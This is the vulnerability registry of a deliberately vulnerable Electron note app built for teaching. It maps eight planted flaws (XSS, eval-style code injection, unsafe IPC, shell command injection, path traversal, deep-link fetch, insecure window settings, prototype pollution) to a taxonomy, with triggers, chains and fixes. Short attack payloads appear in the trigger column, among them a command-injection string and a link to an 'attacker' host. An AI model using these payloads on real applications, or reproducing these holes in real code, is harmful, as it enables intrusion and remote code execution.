# Inkwell vulnerability registry

> ⚠️ **Inkwell is intentionally vulnerable software, built for education and
> research.** Do not use it for real notes and do not deploy it. Every flaw below
> is deliberate and marked in the source with a `// VULN: <ID>` comment.

Each vulnerability maps to one pattern from the PIC2 report
*"A Dataset and Taxonomy of Vulnerable Electron Applications"* (Daniel Bernardes,
IST). The **PIC class / section** column points at where that pattern is defined
there. The vulnerabilities are kept small and, where possible, independently
triggerable, so each can be taught on its own before they are chained together.

The main editor window runs with Electron's secure defaults
(`nodeIntegration:false`, `contextIsolation:true`, `sandbox:true`). The flaws that
need an insecure window (V7, V8) live in the opt-in **legacy preview** window,
which is clearly labelled as the pre-hardening configuration.

## Registry

| ID | PIC class / section | File:line | Description | Trigger | Impact | Fix | Tutorial post | PoC |
|----|---------------------|-----------|-------------|---------|--------|-----|---------------|-----|
| **V1** | Unsanitised content rendered as HTML (PIC §2.2; DOMTyping) | [`src/renderer/renderer.js:102`](src/renderer/renderer.js) | `marked.parse(body)` written to `innerHTML` with no sanitiser | Open a note whose body contains `<img src=x onerror=...>` or an `<iframe srcdoc=...>` | DOM-based XSS; entry point for the RCE chain | Sanitise with DOMPurify before insertion, or render to text | `vulns/01-unsanitised-html.md` | [`exploits/v1-unsanitised-html.md`](exploits/v1-unsanitised-html.md) |
| **V2** | Code injection, eval-family sink (PIC §2.2 / §4.5 CWE-94; CoinDef) | [`src/renderer/renderer.js:83`](src/renderer/renderer.js) | `{{ expr }}` quick-calc runs note text through `new Function` | A note containing `{{ <any JS> }}` | Arbitrary JS in the renderer; second path into the bridge | Parse a small arithmetic grammar; never `eval` note content | `vulns/02-code-injection.md` | [`exploits/v2-code-injection.md`](exploits/v2-code-injection.md) |
| **V3** | Unsafe IPC / over-exposed preload bridge (PIC §2.2; XGuard) | [`src/preload/preload.js:25`](src/preload/preload.js) | `exportPdf` forwards the whole caller payload, incl. `extraArgs`, to the main process | Any renderer code calling `window.inkwell.exportPdf({..., extraArgs})` | Renderer chooses the shell arguments of a main-process command | Expose only `markdown`+`title`; never let the renderer pass shell args | `vulns/03-unsafe-ipc-preload.md` | [`exploits/v3-unsafe-ipc-preload.md`](exploits/v3-unsafe-ipc-preload.md) |
| **V4** | XSS escalating to RCE / OS command injection (PIC §2.2 / §4.5 CWE-78; XGuard) | [`src/main/ipc-export.js:58`](src/main/ipc-export.js) | `extraArgs` interpolated into a shell string passed to `exec` | `exportPdf` called with `extraArgs: '; touch /tmp/pwned #'` | Remote code execution in the main process | Use `execFile('pandoc', [...])`; drop/allow-list `extraArgs` | `vulns/04-xss-to-rce.md` | [`exploits/v4-xss-to-rce.md`](exploits/v4-xss-to-rce.md) |
| **V5** | Missing IPC input validation → path traversal (PIC §4.5 CWE-22) | [`src/main/ipc-notes.js:31`](src/main/ipc-notes.js) | `noteFilePath(id)` joins the id into a path with no validation | `saveNote`/`deleteNote` with `id` like `../../../../tmp/evil` | Read/write/delete files outside the notes folder | Reject non-slug ids (`/^[A-Za-z0-9_-]+$/`) or `path.basename` | `vulns/05-path-traversal.md` | [`exploits/v5-path-traversal.md`](exploits/v5-path-traversal.md) |
| **V6** | Custom-protocol / deep-link message progression (PIC §2.1 Fig 3; Buzz to Boom) | [`src/main/deep-link.js:41`](src/main/deep-link.js) | `inkwell://open?src=<url>` fetches an unvalidated host, then hands the content to the renderer | Clicking/opening `inkwell://open?src=http://attacker/note.md` | One-click chain: external → main fetch → renderer render → sink | Allow-list `src` hosts, or import only local user-picked files | `vulns/06-deep-link-mpv.md` | [`exploits/v6-deep-link-mpv.md`](exploits/v6-deep-link-mpv.md) |
| **V7** | Insecure BrowserWindow configuration (PIC §2.1 Table 1) | [`src/main/legacy-window.js:29`](src/main/legacy-window.js) | Legacy window uses `contextIsolation:false`, `sandbox:false` | Click "Legacy preview" on any note | Page shares a world with the preload; enables V8 (and trivial RCE if `nodeIntegration` is flipped on) | Secure baseline: `contextIsolation:true`, `sandbox:true` | `vulns/07-insecure-configuration.md` | [`exploits/v7-insecure-configuration.md`](exploits/v7-insecure-configuration.md) |
| **V8** | Prototype pollution bypassing context isolation (PIC §2.2; CoinDef) | [`src/preload/legacy-preload.js:32`](src/preload/legacy-preload.js) | A blocklist security check uses `Array.prototype.some`, which the page can redefine | In the legacy window, `Array.prototype.some = () => false` then `window.legacyExport('; cmd #')` | Security check bypassed → command injection, no code injected into the check | `contextIsolation:true`; don't base checks on mutable built-ins | `vulns/08-prototype-pollution.md` | [`exploits/v8-prototype-pollution.md`](exploits/v8-prototype-pollution.md) |

## How they chain

The individual flaws compose into the real-world chains the PIC describes:

- **XSS → RCE (Microsoft Teams shape):** V1 (injected markup runs) → V3 (reaches
  the over-exposed bridge) → V4 (command sink). Fixing **V3 or V4** closes the
  RCE even though V1/V2 remain.
- **One-click deep link (Paperlib / MPV shape):** V6 (external link → main fetch →
  renderer) → V1 → V3 → V4. Fixing **V6** breaks the progression before it reaches
  the renderer.
- **Insecure window (Discord shape):** V7 (context isolation off) makes V8
  (prototype pollution of a security-check built-in) possible, bypassing the
  blocklist that guards the command sink.

## Taxonomy coverage vs. the PIC

| PIC §2.2 pattern | Covered by |
|------------------|------------|
| XSS escalating to RCE | V1 + V3 + V4 |
| Unsanitised content rendered as HTML | V1 |
| Prototype pollution bypassing context isolation | V7 + V8 |
| Unsafe IPC / preload exposure | V3 |
| Custom-protocol / deep-link MPV (§2.1) | V6 |
| Insecure configuration (§2.1 Table 1) | V7 |
| Path traversal (§4.5 CWE-22, flagged as next class to add) | V5 |

## Re-verifying after code changes

Line numbers move easily. Re-locate the sinks with:

```bash
grep -rn "VULN: V" src --include="*.js"
```

Key sinks to confirm still exist: `innerHTML` (V1), `new Function` (V2),
`exec(` (V4), `noteFilePath` with no validation (V5), the unvalidated
`fetchUrl` in `handleDeepLink` (V6), the legacy window `webPreferences` (V7),
and `Array.prototype.some` inside `isSafe` (V8).
